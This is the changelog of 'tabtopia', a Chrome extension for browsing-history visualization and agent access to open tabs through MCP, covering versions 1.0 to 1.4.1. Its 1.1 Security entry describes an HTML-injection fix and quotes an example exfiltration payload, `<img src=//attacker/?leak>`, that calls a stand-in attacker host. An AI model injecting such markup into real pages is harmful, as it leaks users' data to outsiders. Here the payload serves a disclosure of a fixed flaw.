# Changelog

All notable changes to tabtopia are recorded here.

Tabtopia ships as a release archive loaded through
`chrome://extensions` → *Load unpacked*. It is not currently distributed
through the Chrome Web Store.

## [Unreleased]

### Fixed

- Long-tailed letters are no longer cut off in Home titles.
- **Form privacy:** Tabtopia saves typed text only from fields a site declares as
  a search box. It used to also save fields that merely had "search" in their
  name or placeholder.

## [1.4.1] — 2027-01-01

### Added

- **Search filters:** `title:`, `site:`, `url:`, `is:open`, `is:starred`, `last:`,
  `after:`, `before:`, exact phrases in quotes, and `-` to exclude. Typing `:` or
  a prefix lists what can follow it.
- **Search timeline** above the results, showing when each matching page was
  visited.
- **Trails** replaces Graph: visits over a day, week or month, grouped by window
  or activity, with zoom and pan.
- **Frequent destinations** in the Home header, with a chooser for tabs already
  open.
- **Image gallery** for browsing collected page images.
- **Likely next:** a learned next-tab prediction in the address bar (`tt`) and on
  Home. It is experimental, and on by default only for unpacked installs. Turn it
  off in **Options → Predict likely tabs**.

### Changed

- Removing pages from Chrome history also removes them from Tabtopia's own
  navigation and activity records.
- Diagnostic logging is off by default on every page, so titles and addresses no
  longer reach the console unless you turn it on.
- Home no longer shows the Threads panel. Mobile bookmarks say "Opened on
  desktop" only when that was recorded.
- Supplemental archive, GitHub-star and Techmeme sources no longer fetch anything
  in public builds.

### Fixed

- The treemap no longer flashes while loading.
- Study data is trimmed when extension storage runs low.
- Expanded details stay open when Home refreshes.
- Long-tailed letters are no longer cut off in search result titles.
- Session pop-ups show page titles as plain text, so a title containing HTML can't
  add anything to the page. They also stop their graph and keyboard listener when
  closed, and no longer fail on addresses with non-Latin characters.
- Treemap cells without a color of their own get a valid outline.
- The MCP companion matches complete tab addresses, including fragments.

## [1.4.0] — 2026-08-22

The behavior-aware Home release: Tabtopia now recognizes the shape of the
current browsing moment, combines multiple recall sources into one search, and
ships a portable `browser-now` path for both Codex and Claude Code.

### Added

- **State-aware Home** with Launch, Threshold, Reinstatement, Continuation, and
  Handoff behavior. Ranked destinations, recent activity, browsing
  neighborhoods, deferred intentions, and task continuation share one surface.
- **Unified recall search** across open tabs, recent history, bookmarks, saved
  summaries, and optional local archive results, with typeahead, keyboard
  navigation, and evidence-labelled results.
- **Behavior-derived ranking** using revisit history, engagement, recency,
  transition context, habit destinations, and a bounded non-return-window
  estimate.
- Optional discovery panels for archive activity, GitHub stars, and Techmeme.
  Each provider fails closed when its local or network source is unavailable.
- Settings for the Home takeover, search fisheye experiment, and local ranking
  diagnostics.
- A public `browser-now` skill for Codex and other agent-skill clients alongside
  the existing Claude Code skill.

### MCP

- `get_tab_content` can return bounded `text`, semantic `outline`, or labelled
  `interactive` views. Input values and hidden DOM are omitted, and page-derived
  data is explicitly marked untrusted.
- Public setup now distinguishes extension-only use from live-browser MCP use.
  The MCP needs the extension as its browser sensor but does not need private
  archive, embedding, or history services.
- Removed machine-specific MCP configuration from the public tree and added a
  reproducible allowlisted release builder.

### Fixed

- Home now defaults on for packed and ordinary installs instead of being
  accidentally limited to unpacked development installs.
- Persistent browser state, hero metadata, semantic caches, archive rows, and
  GitHub-star data are bounded under storage pressure.
- Window-color caches no longer collide across views.
- Public documentation and vendored-source metadata no longer contain local
  checkout paths.

## [1.3.0] — 2026-07-19

The information landscape release: a coherent visual identity, richer Landmarks,
and faster context across every view.

### Added

- **Landscape identity** across the treemap, graph, sessions, Landmarks, and
  popup, with a new Tabtopia mark, terrain palette, and locally bundled type.
- **Semantic Landmarks map** for bookmarks. Labels adapt across zoom levels,
  stay inside their regions, and keyboard focus follows the active detail.
- **Default context rail** with recent stars and an immediate parser-painted
  shell, so useful interface pixels appear before treemap label layout finishes.
- Reproducible treemap performance benchmark covering startup milestones,
  hover response, SVG measurement, and ordinary tab-navigation redraws.

### Fixed

- **Domain stars disappeared from treemap hover.** They are restored as the
  first section in the context rail, remain visible while the pointer rests,
  and no longer lose races with history lookup.
- The context rail no longer inherits floating-tooltip offsets or crowd the map.
- Popup logo navigation now focuses an existing Tabtopia view or opens one,
  with keyboard activation.
- Session graphs size after modal columns settle, scale with their container,
  and use more of the available plotting area.

### Performance

- The context rail and bookmark hydration begin independently of treemap SVG
  work, removing the visibly blank sidebar interval during startup.
- Treemap label fitting now uses bounded binary search, cutting synchronous SVG
  measurements by roughly 59% in the 40-tab benchmark and eliminating one
  delayed drag-setup timer per cell.
- Graph, Sessions, and Landmarks share a warmed recent-history snapshot instead
  of repeatedly paying cold History DB reads; independent startup lookups run
  concurrently, and session hero images load in one bulk storage read.

## [1.2.0] — 2026-07-18

The MCP release: tabtopia's live browser state, exposed to your agent.

### Added

- **Local MCP companion** (`mcp/`) — two-process design: an always-on loopback
  bridge daemon (WS :8892, Origin-allowlisted to the extension; HTTP :8893) and
  a stateless stdio server spawned per agent session. Four tools:
  `get_context`, `search`, `capture_context`, `get_tab_content`. Open tabs are
  ranked by engagement-seconds × recency — ACT-R base-level activation applied
  to the browser. One runtime dependency (`ws`).
- **`browser-now` skill** for Claude Code ships in-repo
  (`.claude/skills/browser-now/`); `mcp/USAGE-FOR-AGENTS.md` carries the same
  tool-routing guidance for Codex CLI, Gemini CLI, and any other MCP client.
- **OG social card** (`assets/og/`) — deterministic muriel-pipeline generator,
  all text roles at ≥8.3:1 contrast.
- Bidirectional extension bridge: the daemon can request an open tab's DOM
  text on demand (`GET_TAB_CONTENT` round-trip).

### Fixed

- **`get_tab_content` could silently return another tab's content.** The
  extractor's same-domain fallback meant asking for a closed tab while any
  same-site tab was open returned that other tab's text, stamped with the
  requested URL. The MCP path now requires an exact-URL match and errors with
  `tab not open`; the newtab summarizer keeps its fuzzy behavior. Covered by a
  new smoke-test case.
- MCP smoke test isolated from the production daemon (test-scoped ports and
  capture file), so `node test.mjs` can't clobber live state.

## [1.1.1] — 2026-07-16

Icon and asset fixes. Shipped same-day as 1.1, which carried all three of these.

### Fixed

- **The 128px extension icon was actually a 16×16 image**, so Chrome upscaled it
  8× everywhere the large icon appears. Now a true 128×128 of the same
  node-graph design.
- **The fallback favicon was a 0-byte PNG.** `images/default-favicon.png` was
  empty, so the fallback returned from `createLetterFavicon`'s catch block
  rendered broken. It's now an inline `data:` URI, encoded with
  `encodeURIComponent` rather than `btoa` — `btoa` is the most likely thing to
  have thrown on the path that reaches this fallback, so the fallback must not
  depend on it. The empty file is gone.

### Changed

- Icons consolidated under `icons/`; the manifest now also declares the 32px
  size (`icon32.png` already existed but was never referenced).
- Removed `favicon.ico` — a 16×16 leftover nothing referenced. (The remaining
  `favicon.ico` strings in the source resolve *remote* origins, not this file.)

## [1.1] — 2026-07-16

A stability and hardening release. No new features; everything below is a fix to
behavior that was already meant to work.

### Security

- **Escape untrusted page data at HTML sinks.** Every site controls its own
  `document.title`, image `alt` text and URL, and those values flowed unescaped
  into `innerHTML` / d3 `.html()` sinks on the privileged newtab, graph and
  sessions pages. The extension-pages CSP (`script-src 'self'`) blocked injected
  *script*, but markup still rendered — enough to beacon out via
  `<img src=//attacker/?leak>` or spoof the trusted UI. Escaping now happens at
  the sink in `graph-renderer`, `hero_images_display`, `sessions`, `stars` and
  `readout`, via a shared `escapeHtml` in `utility.js` (plus `safeUrl` for `href`
  sinks, where escaping alone still permits `javascript:`).
- `sessions.js` `highlightText()` escapes before inserting highlight markup, and
  matches against an equally-escaped term so queries containing `&`, `<` or `"`
  still highlight.

### Fixed

- **Treemap rendered nothing on a restarted profile.** A single titleless
  restored-tab entry threw in `formatTitle` inside the d3 `.text()` callback and
  aborted the entire draw ("Error initializing page", zero cells).
- **Newtab could hang on load.** `fitTextToCell`'s grow-font loop never
  terminated on empty text — a zero-size bounding box never exceeds the cell.
  Now bounded by `MAX_FONT_SIZE` with an empty-text guard. The `formatTitle` fix
  above made this path *more* reachable, so the two shipped together.
- **Readout sidebar hung on large history databases.** `chrome.history.search`
  ran unbounded; it now looks back 90 days.
- **Readout showed the wrong page on rapid hover.** Async bookmark/history
  fetches raced; a stale response could overwrite a newer one. The render now
  aborts if the hovered cell changed while fetching.
- **Hover broke after the graph refactor** — D3 event listeners are namespaced.
- Duplicate `escapeHtml` in `debug.js`. Being a classic script it never threw,
  but the weaker second definition won (rendering the string `"null"` for null
  input), and it made the file unparseable to ESLint — silently disabling *all*
  linting of `debug.js`.

### Changed

- **Search no longer survives a browser restart.** The intended scope is
  retain-across-tabs, not across sessions; the carrier moved from `localStorage`
  to `chrome.storage.session`. The URL `?q=` parameter is unchanged, live sync
  across open newtabs still works, and the old `localStorage` key is purged on
  load.
- A stale `?q=` no longer resurrects a query that was cleared in another tab.

### Internal

- Playwright e2e suite: **16 tests**, including a boot-health canary asserting
  every view — newtab, graph, sessions, stars, popup, debug — boots with zero
  uncaught page errors, and an escaping spec that drives a hostile `<title>`
  through the tabs API and asserts it materializes no element.
- ESLint is a live gate: `src/` is at **0 errors**. `src/lib/**` is ignored, so
  `--fix` can no longer rewrite the vendored `d3.min.js` / `lunr.min.js`.
- Removed `readout.js.orig`, which sat inside the extension source directory and
  would have been included in a packed build. `*.orig` / `*.rej` / `*.patch` are
  now gitignored.

## [1.0] — 2026-06-17

Standalone browsing-history visualizer: capture, four D3 views (treemap, graph,
sessions, stars), on-device Gemini Nano summarization, Lunr lexical search, local
favicons. No bridge, no MCP, no localhost backend.
